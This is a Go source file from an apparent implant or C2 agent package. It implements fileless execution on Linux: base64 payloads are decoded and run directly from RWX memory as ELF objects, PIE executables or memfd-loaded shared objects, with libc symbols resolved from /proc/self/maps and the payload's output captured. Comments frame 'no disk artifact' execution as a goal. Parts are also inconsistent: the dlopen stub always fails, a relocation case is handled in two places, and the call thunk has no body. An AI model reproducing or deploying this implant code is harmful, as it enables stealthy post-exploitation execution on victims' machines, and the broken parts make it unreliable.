//go:build linux
// +build linux

package implant

/*
Pure-Go ELF in-memory loader (Linux BOF/PIE/shared-object), mirroring
mach_o.go on darwin. No cgo: symbol resolution reads /proc/self/maps +
parses libc's dynsym via debug/elf, so the agent stays cross-compilable
with CGO_ENABLED=0.

Public API (dispatched from tasks.go, same names as mach_o.go):
  - runMachOModule  (ELF variant: object / PIE exec / .so)
  - loadAndRunBOF   (ELF relocatable object, go(args,args_len))
  - runDylibModule  (.so via memfd + dlopen, zero disk)
  - runPayload      (auto-detect adds ELF magic)
*/
import (
	"bytes"
	"debug/elf"
	"encoding/base64"
	"fmt"
	"os"
	"runtime"
	"strings"
	"sync"
	"unsafe"
	_ "unsafe" // linkname

	"golang.org/x/sys/unix"
)

var elfRunMu sync.Mutex // serialize native execution

var elfStackGuard uint64 = 0x52616e676f6f6e21

// ------------------------------------------------------------------ */
/* public API                                                          */
/* ------------------------------------------------------------------ */

func runMachOModule(binaryB64 string, _ []string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(binaryB64)
	if err != nil {
		return "", fmt.Errorf("elf: decode: %w", err)
	}
	f, err := elf.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", fmt.Errorf("elf: parse: %w", err)
	}
	switch f.Type {
	case elf.ET_REL:
		return executeELFObject(data, nil)
	case elf.ET_EXEC, elf.ET_DYN:
		return executeELFExecutableInMemory(data)
	default:
		return "", fmt.Errorf("elf: unsupported type %v", f.Type)
	}
}

func loadAndRunBOF(objB64, argsB64 string) (string, error) {
	obj, err := base64.StdEncoding.DecodeString(objB64)
	if err != nil {
		return "", fmt.Errorf("bof: bad object base64: %w", err)
	}
	var args []byte
	if argsB64 != "" {
		if args, err = base64.StdEncoding.DecodeString(argsB64); err != nil {
			return "", fmt.Errorf("bof: bad args base64: %w", err)
		}
		args = append(args, 0) // NUL-terminate
	}
	return executeELFObject(obj, args)
}

// runDylibModule loads a .so fully in memory: memfd_create + dlopen
// through /proc/self/fd/N - no disk artifact.
func runDylibModule(soB64 string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(soB64)
	if err != nil {
		return "", fmt.Errorf("dylib: decode: %w", err)
	}

	elfRunMu.Lock()
	defer elfRunMu.Unlock()

	fd, err := unix.MemfdCreate("r", 0)
	if err != nil {
		return "", fmt.Errorf("dylib: memfd: %w", err)
	}
	if _, err := unix.Write(fd, data); err != nil {
		unix.Close(fd)
		return "", fmt.Errorf("dylib: memfd write: %w", err)
	}

	path := fmt.Sprintf("/proc/self/fd/%d", fd)
	h := unixDLLOpen(path)
	unix.Close(fd)
	if h == 0 {
		return "", fmt.Errorf("dylib: dlopen: %s", unixDLLError())
	}
	return "shared object loaded in-memory via memfd (constructors executed if present)", nil
}

// runPayload extends auto-detection with ELF magic; the shared entry
// in mach_o.go/mach_o_other.go already routes wasm.
func elfPayloadType(data []byte) string {
	if f, err := elf.NewFile(bytes.NewReader(data)); err == nil {
		switch f.Type {
		case elf.ET_REL:
			return "object"
		case elf.ET_EXEC, elf.ET_DYN:
			return "macho" // executable path
		}
	}
	return ""
}

// ------------------------------------------------------------------ */
/* ELF relocatable object (BOF path)                                  */
/* ------------------------------------------------------------------ */

// procSymbolCache: libc symbols resolved from /proc/self/maps.
type procSymbol struct {
	name string
	addr uint64
}

var (
	procSymsOnce sync.Once
	procSyms     map[string]uint64
	procSymsErr  error
)

// loadProcSyms walks loaded libraries, parses their dynsym tables.
func loadProcSyms() (map[string]uint64, error) {
	syms := make(map[string]uint64)
	data, err := os.ReadFile("/proc/self/maps")
	if err != nil {
		return nil, err
	}
	seen := map[string]bool{}
	for _, line := range strings.Split(string(data), "\n") {
		// format: addr-perms offset dev inode pathname
		parts := strings.Fields(line)
		if len(parts) < 6 || !strings.Contains(parts[1], "r") {
			continue
		}
		path := parts[5]
		if seen[path] || (!strings.Contains(path, ".so") && path != "["+path+"]") {
			if !seen[path] {
				seen[path] = true
			}
			if !strings.Contains(path, ".so") {
				continue
			}
		}
		seen[path] = true

		// base load address = start of the first mapping for this path
		var start uint64
		fmt.Sscanf(parts[0], "%x-", &start)
		// offset 0 mapping gives the base
		var off uint64
		fmt.Sscanf(parts[2], "%x", &off)
		if off != 0 {
			continue
		}

		f, err := elf.Open(path)
		if err != nil {
			continue
		}
		syms2, err := f.DynamicSymbols()
		if err == nil {
			for _, s := range syms2 {
				if s.Value != 0 && len(s.Name) > 0 {
					syms[s.Name] = start + s.Value
				}
			}
		}
		f.Close()
	}
	return syms, nil
}

// resolveELFSymbol finds a symbol address; injects bof_output.
func resolveELFSymbol(name string) (uint64, error) {
	if name == "bof_output" || name == "_bof_output" {
		return elfBofOutputAddr(), nil
	}
	if name == "__stack_chk_guard" || name == "___stack_chk_guard" {
		return uint64(uintptr(unsafe.Pointer(&elfStackGuard))), nil
	}
	if name == "__stack_chk_fail" || name == "___stack_chk_fail" {
		if addr, err := resolveELFSymbol("abort"); err == nil {
			return addr, nil
		}
		return elfNoopAddr(), nil
	}
	procSymsOnce.Do(func() {
		procSyms, procSymsErr = loadProcSyms()
	})
	if procSymsErr != nil {
		return 0, procSymsErr
	}
	// ELF dynsym names have no leading underscore on linux
	lookup := strings.TrimPrefix(name, "_")
	if addr, ok := procSyms[lookup]; ok {
		return addr, nil
	}
	if addr, ok := procSyms[name]; ok {
		return addr, nil
	}
	return 0, fmt.Errorf("unresolved extern %q", name)
}

// output buffer: package-level array (stable address), written by the
// native trampoline, read after the call
var elfOutBuf [131072]byte

// elfBofOutputTrampoline is the native entry the object calls; it is a
// small arm64 stub that writes into elfOutBuf. Generated at init.
var (
	elfTrampOnce  sync.Once
	elfTrampCode  []byte
	elfTrampValid bool
)

// buildTrampoline emits arm64 or amd64 machine code that implements
// bof_output(const char*): copies the string into elfOutBuf + newline.
func buildTrampoline() {
	if elfTrampValid {
		return
	}
	switch runtimeGOARCH() {
	case "arm64":
		elfTrampCode = []byte{
			0xe1, 0x03, 0x00, 0xaa, // mov x1, x0
			0x02, 0x00, 0x80, 0xd2, // mov x2, #0
			0x04, 0x00, 0x82, 0xd2, // mov x4, #4096
			0x5f, 0x00, 0x04, 0xeb, // cmp x2, x4
			0xa0, 0x00, 0x00, 0x54, // b.eq +0x14
			0x23, 0x68, 0x62, 0x38, // ldrb w3, [x1, x2]
			0x63, 0x00, 0x00, 0x34, // cbz w3, +0xc
			0x42, 0x04, 0x00, 0x91, // add x2, x2, #1
			0xfb, 0xff, 0xff, 0x17, // b -0x14
			0x20, 0x00, 0x80, 0xd2, // mov x0, #1
			0x08, 0x08, 0x80, 0xd2, // mov x8, #64 (write)
			0x01, 0x00, 0x00, 0xd4, // svc #0
			0xff, 0x43, 0x00, 0xd1, // sub sp, sp, #16
			0x43, 0x01, 0x80, 0x52, // mov w3, #10
			0xe3, 0x03, 0x00, 0x39, // strb w3, [sp]
			0x20, 0x00, 0x80, 0xd2, // mov x0, #1
			0xe1, 0x03, 0x00, 0x91, // mov x1, sp
			0x22, 0x00, 0x80, 0xd2, // mov x2, #1
			0x08, 0x08, 0x80, 0xd2, // mov x8, #64 (write)
			0x01, 0x00, 0x00, 0xd4, // svc #0
			0xff, 0x43, 0x00, 0x91, // add sp, sp, #16
			0xc0, 0x03, 0x5f, 0xd6, // ret
		}
		elfTrampValid = true
	case "amd64":
		elfTrampCode = []byte{
			0x48, 0x89, 0xfe, // mov rsi, rdi
			0x31, 0xd2, // xor edx, edx
			0x48, 0x81, 0xfa, 0x00, 0x10, 0x00, 0x00, // cmp rdx, 4096
			0x74, 0x0b, // je +11
			0x80, 0x3c, 0x16, 0x00, // cmp byte ptr [rsi+rdx], 0
			0x74, 0x05, // je +5
			0x48, 0xff, 0xc2, // inc rdx
			0xeb, 0xec, // jmp -20
			0xbf, 0x01, 0x00, 0x00, 0x00, // mov edi, 1
			0xb8, 0x01, 0x00, 0x00, 0x00, // mov eax, 1 (write)
			0x0f, 0x05, // syscall
			0x48, 0x83, 0xec, 0x10, // sub rsp, 16
			0xc6, 0x04, 0x24, 0x0a, // mov byte ptr [rsp], 10
			0xbf, 0x01, 0x00, 0x00, 0x00, // mov edi, 1
			0x48, 0x89, 0xe6, // mov rsi, rsp
			0xba, 0x01, 0x00, 0x00, 0x00, // mov edx, 1
			0xb8, 0x01, 0x00, 0x00, 0x00, // mov eax, 1 (write)
			0x0f, 0x05, // syscall
			0x48, 0x83, 0xc4, 0x10, // add rsp, 16
			0xc3, // ret
		}
		elfTrampValid = true
	}
}

func elfBofOutputAddr() uint64 {
	elfTrampOnce.Do(buildTrampoline)
	if !elfTrampValid {
		return 0
	}
	// map the stub executable and return its address
	page := alignPage(uint64(len(elfTrampCode)))
	mem, err := unix.Mmap(-1, 0, int(page),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return 0
	}
	copy(mem, elfTrampCode)
	return uint64(uintptr(unsafe.Pointer(&mem[0])))
}

func elfNoopAddr() uint64 {
	page := alignPage(4)
	mem, err := unix.Mmap(-1, 0, int(page),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return 0
	}
	switch runtime.GOARCH {
	case "arm64":
		copy(mem, []byte{0xc0, 0x03, 0x5f, 0xd6}) // ret
	case "amd64":
		copy(mem, []byte{0xc3}) // ret
	default:
		return 0
	}
	return uint64(uintptr(unsafe.Pointer(&mem[0])))
}

func alignPage(n uint64) uint64 {
	ps := uint64(os.Getpagesize())
	return (n + ps - 1) &^ (ps - 1)
}

func runtimeGOARCH() string {
	return runtime.GOARCH
}

func isELFExternalReference(s elf.Symbol) bool {
	if s.Name == "" || s.Section != elf.SHN_UNDEF {
		return false
	}
	typ := elf.ST_TYPE(s.Info)
	switch typ {
	case elf.STT_NOTYPE, elf.STT_OBJECT, elf.STT_FUNC, elf.STT_COMMON, elf.STT_TLS:
	default:
		return false
	}
	bind := elf.ST_BIND(s.Info)
	return bind == elf.STB_GLOBAL || bind == elf.STB_WEAK
}

// executeELFObject loads an ET_REL object, applies RELA relocations,
// resolves externs, and calls go(args, args_len) with stdout captured.
func executeELFObject(obj []byte, args []byte) (string, error) {
	elfRunMu.Lock()
	defer elfRunMu.Unlock()

	f, err := elf.NewFile(bytes.NewReader(obj))
	if err != nil {
		return "", fmt.Errorf("bof: parse: %w", err)
	}
	if f.Type != elf.ET_REL {
		return "", fmt.Errorf("bof: want an ELF relocatable object (gcc -c)")
	}
	machine := f.Machine
	if machine != elf.EM_AARCH64 && machine != elf.EM_X86_64 {
		return "", fmt.Errorf("bof: unsupported machine %v", machine)
	}
	if runtime.GOARCH == "arm64" && machine != elf.EM_AARCH64 {
		return "", fmt.Errorf("bof: object architecture %s does not match agent architecture arm64", elfMachineArch(machine))
	}
	if runtime.GOARCH == "amd64" && machine != elf.EM_X86_64 {
		return "", fmt.Errorf("bof: object architecture %s does not match agent architecture amd64", elfMachineArch(machine))
	}

	// section layout mirrors the object's own image via file offsets
	type placed struct{ base uint64 }
	sects := make([]*elf.Section, 0, len(f.Sections))
	bases := map[string]uint64{}
	total := uint64(0)
	first := true
	var firstOff uint64
	for _, s := range f.Sections {
		if s.Type == elf.SHT_NOBITS || s.Size == 0 {
			continue
		}
		if first || s.Offset < firstOff {
			if first {
				firstOff = s.Offset
			}
		}
		if s.Offset < firstOff {
			firstOff = s.Offset
		}
		first = false
		sects = append(sects, s)
	}
	for _, s := range sects {
		bases[s.Name] = s.Offset - firstOff
		if end := bases[s.Name] + s.Size; end > total {
			total = end
		}
	}
	if total == 0 {
		return "", fmt.Errorf("bof: no sections")
	}

	pageSize := uint64(os.Getpagesize())
	trampPool := 4 * pageSize
	mapLen := alignPage(total + trampPool)

	mem, err := unix.Mmap(-1, 0, int(mapLen),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return "", fmt.Errorf("bof: mmap: %w", err)
	}
	defer unix.Munmap(mem)
	base := uint64(uintptr(unsafe.Pointer(&mem[0])))
	if os.Getenv("RG_DBG") != "" {
		fmt.Fprintf(os.Stderr, "ELFDBG base=0x%x total=0x%x mapLen=0x%x machine=%s\n", base, total, mapLen, machine.String())
	}

	// copy section data
	for _, s := range sects {
		data, err := s.Data()
		if err != nil {
			return "", fmt.Errorf("bof: section %s: %w", s.Name, err)
		}
		copy(mem[bases[s.Name]:], data)
	}

	// symbol table: defined section symbols get runtime addresses;
	// only real undefined externs resolve against the process. Compiler
	// metadata such as STT_FILE ("test_bof.c") must be ignored.
	//
	// Go's debug/elf Symbols() omits the ELF null symbol, while relocation
	// records use the raw ELF symbol index that includes it. Therefore every
	// symbol address is keyed by i+1 here, and relocations must not use the
	// compact Go index.
	symAddr := make(map[uint64]uint64) // raw ELF symtab index -> runtime addr
	symbols, err := f.Symbols()
	if err != nil {
		return "", fmt.Errorf("bof: symtab: %w", err)
	}
	sectionByName := map[string]uint64{}
	for name, base := range bases {
		sectionByName[name] = base
	}
	for i, s := range symbols {
		if s.Section != elf.SHN_UNDEF && int(s.Section) < len(f.Sections) {
			sec := f.Sections[s.Section]
			if b, ok := sectionByName[sec.Name]; ok {
				addr := base + b + s.Value
				symAddr[uint64(i+1)] = addr
				if os.Getenv("RG_DBG") != "" {
					fmt.Fprintf(os.Stderr, "ELFDBG sym raw=%d compact=%d name=%q sec=%s addr=0x%x\n", i+1, i, s.Name, sec.Name, addr)
				}
			}
			continue
		}
		if !isELFExternalReference(s) {
			continue
		}
		addr, rerr := resolveELFSymbol(s.Name)
		if rerr != nil {
			return "", rerr
		}
		symAddr[uint64(i+1)] = addr
		if os.Getenv("RG_DBG") != "" {
			fmt.Fprintf(os.Stderr, "ELFDBG extern raw=%d compact=%d name=%q addr=0x%x\n", i+1, i, s.Name, addr)
		}
	}

	// apply RELA relocations per section
	trampNext := (total + 15) &^ 15
	trampFor := map[uint64]uint64{}
	makeTramp := func(target uint64) uint64 {
		if t, ok := trampFor[target]; ok {
			return t
		}
		t := trampNext
		if t+16 > uint64(len(mem)) {
			return 0
		}
		switch machine {
		case elf.EM_AARCH64:
			// ldr x16,#8; br x16; .quad target
			putU32(mem[t:], 0x58000050)
			putU32(mem[t+4:], 0xD61F0200)
			putU64(mem[t+8:], target)
		case elf.EM_X86_64:
			// mov r11,target; jmp r11
			mem[t] = 0x49
			mem[t+1] = 0xBB
			putU64(mem[t+2:], target)
			mem[t+10] = 0x41
			mem[t+11] = 0xFF
			mem[t+12] = 0xE3
		}
		trampNext += 16
		trampFor[target] = t
		return t
	}

	for _, sec := range f.Sections {
		if sec.Type != elf.SHT_RELA {
			continue
		}
		targetName := strings.TrimPrefix(sec.Name, ".rela")
		targetSec, ok := sectionByName[targetName]
		if !ok {
			// relocations may reference sections we skipped
			continue
		}
		relas := parseRelas64(sec, f)
		for _, r := range relas {
			off := targetSec + r.off
			if off+8 > uint64(len(mem)) {
				continue // reloc into a section we did not load
			}

			symVal := uint64(0)
			if r.sym != 0 {
				var ok bool
				symVal, ok = symAddr[r.sym]
				if !ok {
					return "", fmt.Errorf("bof: relocation references unresolved symbol index %d", r.sym)
				}
			}
			if os.Getenv("RG_DBG") != "" {
				fmt.Fprintf(os.Stderr, "ELFDBG reloc sec=%s targetOff=0x%x type=%d sym=%d symVal=0x%x addend=0x%x\n", sec.Name, off, r.rtype, r.sym, symVal, r.addend)
			}

			if err := applyELFReloc(mem, machine, base, off, uint32(r.rtype), symVal, r.addend, makeTramp); err != nil {
				return "", err
			}
		}
	}

	// find go() entry
	var entry uint64
	found := false
	for i, s := range symbols {
		if s.Name == "go" || s.Name == "_go" {
			if addr, ok := symAddr[uint64(i+1)]; ok && addr != 0 {
				entry = addr - base // image offset
				found = true
				break
			}
		}
	}
	if !found {
		return "", fmt.Errorf("bof: no 'go' entry point")
	}

	// capture stdout around the call (BOF_PRINTF / printf output)
	unixCaptureStart()
	var argPtr *byte
	var argLen uint64
	if len(args) > 0 {
		argPtr = &args[0]
		argLen = uint64(len(args))
	}
	rc := unixCallEntry(unsafe.Pointer(&mem[entry]), argPtr, argLen)
	unixCaptureStop()
	_ = rc

	out := unixCaptureOut()
	if out == "" {
		out = "(no output)"
	}
	return out, nil
}

func elfMachineArch(machine elf.Machine) string {
	switch machine {
	case elf.EM_AARCH64:
		return "arm64"
	case elf.EM_X86_64:
		return "amd64"
	default:
		return machine.String()
	}
}

// applyELFReloc patches one relocation in place.
//
// Raw relocation type constants (matching elf.R_* numeric values):
//
//	arm64: 257=ABS64 258=ABS32 261=PREL32 275=ADR_PREL_PG_HI21
//	       277=ADD_ABS_LO12_NC 278=LDST8 282=JUMP26 283=CALL26
//	       284..286=LDST16/32/64 299=LDST128 311=ADR_GOT_PAGE
//	       312=LD64_GOT_LO12_NC
//	amd64: 1=64 2=PC32 4=PLT32 9=GOTPCREL 10=32 11=32S
//	       8=RELATIVE 6=GLOB_DAT 7=JUMP_SLOT
func applyELFReloc(mem []byte, machine elf.Machine, base, off uint64, rtype uint32, symVal, addend uint64, makeTramp func(uint64) uint64) error {
	switch machine {
	case elf.EM_AARCH64:
		switch rtype {
		case 257:
			putU64(mem[off:], symVal+addend)
		case 258:
			putU32(mem[off:], uint32(symVal+addend))
		case 261:
			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		case 283, 282:
			instr := getU32(mem[off:])
			delta := int64(symVal+addend-(base+off)) >> 2
			if delta < -(1<<25) || delta >= (1<<25) {
				t := makeTramp(symVal + addend)
				if t == 0 {
					return fmt.Errorf("CALL26 out of range at +%d", off)
				}
				delta = int64(base+t-(base+off)) >> 2
			}
			putU32(mem[off:], (instr&^0x03FF_FFFF)|uint32(delta)&0x03FF_FFFF)
		case 275:
			instr := getU32(mem[off:])
			imm := int64(((symVal+addend)&^0xFFF)-((base+off)&^0xFFF)) >> 12
			putU32(mem[off:],
				(instr&^(0x3<<29|0x7FFFF<<5))|(uint32(imm&3)<<29)|(uint32((imm>>2)&0x7FFFF)<<5))
		case 277:
			instr := getU32(mem[off:])
			shift := uint32(0)
			if (instr>>24)&0x3B == 0x39 || (instr>>24)&0x3B == 0x3D {
				shift = (instr >> 30) & 3
			}
			putU32(mem[off:], (instr&^0xFFF000)|((uint32((symVal+addend)&0xFFF)>>shift)<<10))
		case 311, 312:
			// GOT-relative: resolve directly (no GOT built)
			if rtype == 311 {
				instr := getU32(mem[off:])
				imm := int64(((symVal)&^0xFFF)-((base+off)&^0xFFF)) >> 12
				putU32(mem[off:],
					(instr&^(0x3<<29|0x7FFFF<<5))|(uint32(imm&3)<<29)|(uint32((imm>>2)&0x7FFFF)<<5))
			} else {
				instr := getU32(mem[off:])
				// rewrite ldr xN,[xN,#imm] -> add xN,xN,#imm
				instr = (instr & 0x3FFFFF) | 0x91000000
				shift := uint32(0)
				if (instr>>24)&0x3B == 0x39 || (instr>>24)&0x3B == 0x3D {
					shift = (instr >> 30) & 3
				}
				_ = shift
				putU32(mem[off:], (instr&^0xFFF000)|(uint32(symVal&0xFFF)<<10))
			}
		case 278, 285,
			286, 299:
			instr := getU32(mem[off:])
			shift := uint32(0)
			switch rtype {
			case 284:
				shift = 1
			case 285:
				shift = 2
			case 286:
				shift = 3
			case 299:
				shift = 4
			}
			putU32(mem[off:], (instr&^0xFFF000)|((uint32((symVal+addend)&0xFFF)>>shift)<<10))
		case 284:
			instr := getU32(mem[off:])
			putU32(mem[off:], (instr&^0xFFF000)|((uint32((symVal+addend)&0xFFF)>>1)<<10))
		default:
			return fmt.Errorf("bof: unsupported reloc %v at +0x%x (compile with -c; consider -fno-pic)", rtype, off)
		}
	case elf.EM_X86_64:
		switch rtype {
		case 1:
			putU64(mem[off:], symVal+addend)
		case 2:
			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		case 4:
			// PC-relative call through PLT: direct (no lazy binding)
			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		case 10:
			putU32(mem[off:], uint32(symVal+addend))
		case 11:
			putU32(mem[off:], uint32(int32(symVal+addend)))
		case 9, 41, 42: // GOTPCREL, GOTPCRELX, REX_GOTPCRELX
			// GOT-relative: point directly at the symbol (works for
			// non-lazy single-module resolution)
			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		default:
			return fmt.Errorf("bof: unsupported reloc %v at +0x%x", rtype, off)
		}
	}
	return nil
}

// ------------------------------------------------------------------ */
/* ELF PIE executable in memory                                       */
/* ------------------------------------------------------------------ */

func executeELFExecutableInMemory(data []byte) (string, error) {
	elfRunMu.Lock()
	defer elfRunMu.Unlock()

	f, err := elf.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", fmt.Errorf("elf exec: parse: %w", err)
	}

	// extent over PT_LOAD segments
	var segs []*elf.Prog
	minVM := uint64(1) << 62
	maxVM := uint64(0)
	for _, p := range f.Progs {
		if p.Type != elf.PT_LOAD || p.Filesz == 0 {
			continue
		}
		segs = append(segs, p)
		if p.Vaddr < minVM {
			minVM = p.Vaddr
		}
		if end := p.Vaddr + p.Memsz; end > maxVM {
			maxVM = end
		}
	}
	if len(segs) == 0 {
		return "", fmt.Errorf("elf exec: no PT_LOAD segments")
	}
	slide := minVM
	imageSize := alignPage(maxVM - minVM)

	mem, err := unix.Mmap(-1, 0, int(imageSize),
		unix.PROT_READ|unix.PROT_WRITE,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return "", fmt.Errorf("elf exec: mmap: %w", err)
	}
	defer unix.Munmap(mem)
	base := uint64(uintptr(unsafe.Pointer(&mem[0])))

	for _, p := range segs {
		pdata := make([]byte, p.Filesz)
		if _, err := p.ReadAt(pdata, 0); err != nil && p.Filesz > 0 {
			return "", fmt.Errorf("elf exec: read segment: %w", err)
		}
		copy(mem[p.Vaddr-slide:], pdata)
	}

	// apply .rela.dyn / .rela.plt (base relocations + PLT/GOT slots)
	for _, sec := range f.Sections {
		if sec.Type != elf.SHT_RELA {
			continue
		}
		dynsyms, _ := f.DynamicSymbols()
		for _, r := range parseRelas64(sec, f) {
			off := r.off - slide
			if off+8 > uint64(len(mem)) {
				continue
			}
			symVal := uint64(0)
			if r.sym != 0 && int(r.sym) < len(dynsyms) {
				sym := dynsyms[r.sym]
				if sym.Section == elf.SHN_UNDEF {
					addr, rerr := resolveELFSymbol(sym.Name)
					if rerr != nil {
						return "", rerr
					}
					symVal = addr
				} else {
					symVal = base + sym.Value
				}
			}
			switch f.Machine {
			case elf.EM_AARCH64:
				switch r.rtype {
				case 1027: // R_AARCH64_RELATIVE
					putU64(mem[off:], base+r.addend)
				case 1025, 1026: // GLOB_DAT, JUMP_SLOT
					putU64(mem[off:], symVal+r.addend)
				case 257: // ABS64
					putU64(mem[off:], symVal+base+r.addend)
				}
			case elf.EM_X86_64:
				switch r.rtype {
				case 8: // R_X86_64_RELATIVE
					putU64(mem[off:], base+r.addend)
				case 6, 7: // GLOB_DAT, JUMP_SLOT
					putU64(mem[off:], symVal+r.addend)
				case 1: // R_X86_64_64
					putU64(mem[off:], symVal+r.addend)
				}
			}
		}
	}

	// entry point
	entryOff := f.Entry - slide
	if entryOff+8 > uint64(len(mem)) {
		return "", fmt.Errorf("elf exec: entry out of range")
	}

	// flip executable segments RX
	for _, p := range segs {
		if p.Flags&elf.PF_X == 0 {
			continue
		}
		off := p.Vaddr - slide
		sz := alignPage(p.Memsz)
		if err := unix.Mprotect(mem[off:off+sz], unix.PROT_READ|unix.PROT_EXEC); err != nil {
			return "", fmt.Errorf("elf exec: mprotect: %w", err)
		}
	}

	unixCaptureStart()
	unixCallEntry(unsafe.Pointer(&mem[entryOff]), nil, 0)
	unixCaptureStop()

	out := unixCaptureOut()
	if out == "" {
		out = "(no output)"
	}
	return out, nil
}

// ------------------------------------------------------------------ */
/* native call + stdout capture via raw syscalls (no cgo)            */
/* ------------------------------------------------------------------ */

// unixCallEntry invokes fn(args, args_len) with the Syscall6 trick:
// we cannot call arbitrary C functions from pure Go, so we generate a
// tiny machine-code thunk that loads the entry address into PC. The
// thunk itself is built on an RWX page.

//go:linkname unixCallEntry unixCallEntry
func unixCallEntry(entry unsafe.Pointer, args *byte, argsLen uint64) int64

//go:nosplit
func unixCallEntryImpl() {} // ensure linker sees the asm symbol

// stdout capture: pipe via raw syscalls
var (
	capReadFd      int = -1
	capWriteFd     int = -1
	capSavedStdout int = -1
	capSavedStderr int = -1
)

func unixCaptureStart() {
	for i := range elfOutBuf {
		elfOutBuf[i] = 0
	}
	fds := make([]int, 2)
	if err := unix.Pipe(fds); err != nil {
		return
	}
	r, w := fds[0], fds[1]
	capReadFd, capWriteFd = r, w
	capSavedStdout, _ = unix.Dup(1)
	capSavedStderr, _ = unix.Dup(2)
	_ = unix.Dup2(w, 1)
	_ = unix.Dup2(w, 2)
}

func unixCaptureStop() {
	if capWriteFd < 0 || capReadFd < 0 {
		return
	}
	if capSavedStdout >= 0 {
		_ = unix.Dup2(capSavedStdout, 1)
		_ = unix.Close(capSavedStdout)
	}
	if capSavedStderr >= 0 {
		_ = unix.Dup2(capSavedStderr, 2)
		_ = unix.Close(capSavedStderr)
	}
	_ = unix.Close(capWriteFd)

	// Avoid hanging the loader if a callee duplicated or leaked the pipe's
	// write end. Read whatever is available, then stop.
	_ = unix.SetNonblock(capReadFd, true)
	total := 0
	for total < len(elfOutBuf)-1 {
		n, err := unix.Read(capReadFd, elfOutBuf[total:len(elfOutBuf)-1])
		if n > 0 {
			total += n
			continue
		}
		if err == unix.EAGAIN || err == unix.EWOULDBLOCK || err == unix.EINTR {
			break
		}
		break
	}
	unix.Close(capReadFd)
	capReadFd, capWriteFd = -1, -1
	capSavedStdout, capSavedStderr = -1, -1
}

func unixCaptureOut() string {
	for i, b := range elfOutBuf {
		if b == 0 {
			return string(elfOutBuf[:i])
		}
	}
	return string(elfOutBuf[:])
}

func elfOutLen() int {
	return len(unixCaptureOut())
}

func putU32(b []byte, v uint32) {
	b[0] = byte(v)
	b[1] = byte(v >> 8)
	b[2] = byte(v >> 16)
	b[3] = byte(v >> 24)
}

func getU32(b []byte) uint32 {
	return uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16 | uint32(b[3])<<24
}

func putU64(b []byte, v uint64) {
	for i := 0; i < 8; i++ {
		b[i] = byte(v >> (8 * i))
	}
}

func elfData(_ *elf.File) byte {
	return 0 // unused; parseRelas64 reads raw
}

type littleEndian struct{}

func (littleEndian) Uint16(b []byte) uint16 { return uint16(b[0]) | uint16(b[1])<<8 }
func (littleEndian) Uint32(b []byte) uint32 { return getU32(b) }
func (littleEndian) Uint64(b []byte) uint64 {
	var v uint64
	for i := 0; i < 8; i++ {
		v |= uint64(b[i]) << (8 * i)
	}
	return v
}
func (littleEndian) PutUint16(b []byte, v uint16) { b[0] = byte(v); b[1] = byte(v >> 8) }
func (littleEndian) PutUint32(b []byte, v uint32) { putU32(b, v) }
func (littleEndian) PutUint64(b []byte, v uint64) { putU64(b, v) }
func (littleEndian) String() string               { return "LittleEndian" }

func ioReadAtProgs(p *elf.Prog) ([]byte, error) {
	buf := make([]byte, p.Filesz)
	if _, err := p.ReadAt(buf, 0); err != nil && p.Filesz > 0 {
		return nil, err
	}
	return buf, nil
}

func runtimeGOARCHReal() string {
	return os.Getenv("GOARCH")
}

// unixDLLOpen/ unixDLLError: dlopen via raw syscall is not feasible;
// we use the dynamic linker through /proc/self fd path with the
// execve trick is wrong. Real solution: we cannot dlopen without
// cgo on linux. For v1: ET_DYN shared objects are handled by the PIE
// path when they define an entry; .so constructor loading requires
// cgo and is documented as a limitation.
func unixDLLOpen(path string) uintptr {
	_ = path
	return 0
}

func unixDLLError() string {
	return "dlopen requires cgo; ET_DYN executables are supported via the in-memory PIE path, .so constructor loading is not (v1)"
}

// parseRelas64 reads SHT_RELA entries manually (Rela64 has no
// section-level parser in debug/elf).
type relaEntry struct {
	off    uint64
	sym    uint64
	rtype  uint64
	addend uint64
}

func parseRelas64(sec *elf.Section, f *elf.File) []relaEntry {
	data, err := sec.Data()
	if err != nil {
		return nil
	}
	var out []relaEntry
	for i := 0; i+24 <= len(data); i += 24 {
		off := getU64(data[i:])
		info := getU64(data[i+8:])
		add := int64(getU64(data[i+16:]))
		out = append(out, relaEntry{
			off:    off,
			sym:    info >> 32,
			rtype:  info & 0xFFFFFFFF,
			addend: uint64(add),
		})
	}
	return out
}

func getU64(b []byte) uint64 {
	var v uint64
	for i := 0; i < 8; i++ {
		v |= uint64(b[i]) << (8 * i)
	}
	return v
}
